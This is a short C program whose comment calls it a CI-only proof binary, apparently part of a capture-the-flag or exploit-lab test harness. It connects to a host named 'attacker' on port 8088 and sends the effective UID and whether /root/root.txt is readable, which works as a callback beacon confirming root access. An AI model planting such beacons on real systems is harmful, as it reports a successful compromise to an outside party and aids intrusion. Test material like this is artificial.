/*
 * CI-only proof ELF. It never reads the Root Flag or invokes a shell.
 * It reports only effective UID and whether the root-only file is readable.
 * The callback is reachable only on the isolated CI Docker network.
 */
#include <stdio.h>
#include <unistd.h>
#include <string.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <netdb.h>

int main(void) {
    struct addrinfo hints, *result = NULL;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo("attacker", "8088", &hints, &result) != 0) return 2;
    int fd = socket(result->ai_family, result->ai_socktype, result->ai_protocol);
    if (fd < 0) { freeaddrinfo(result); return 3; }
    if (connect(fd, result->ai_addr, result->ai_addrlen) != 0) {
        close(fd); freeaddrinfo(result); return 4;
    }
    freeaddrinfo(result);
    char request[256];
    int uid = (int)geteuid();
    int readable = (access("/root/root.txt", R_OK) == 0) ? 1 : 0;
    int length = snprintf(request, sizeof(request),
        "GET /root-proof?uid=%d&readable=%d HTTP/1.0\r\nHost: attacker\r\nConnection: close\r\n\r\n",
        uid, readable);
    if (length <= 0 || write(fd, request, (size_t)length) != length) {
        close(fd); return 5;
    }
    close(fd);
    return 0;
}
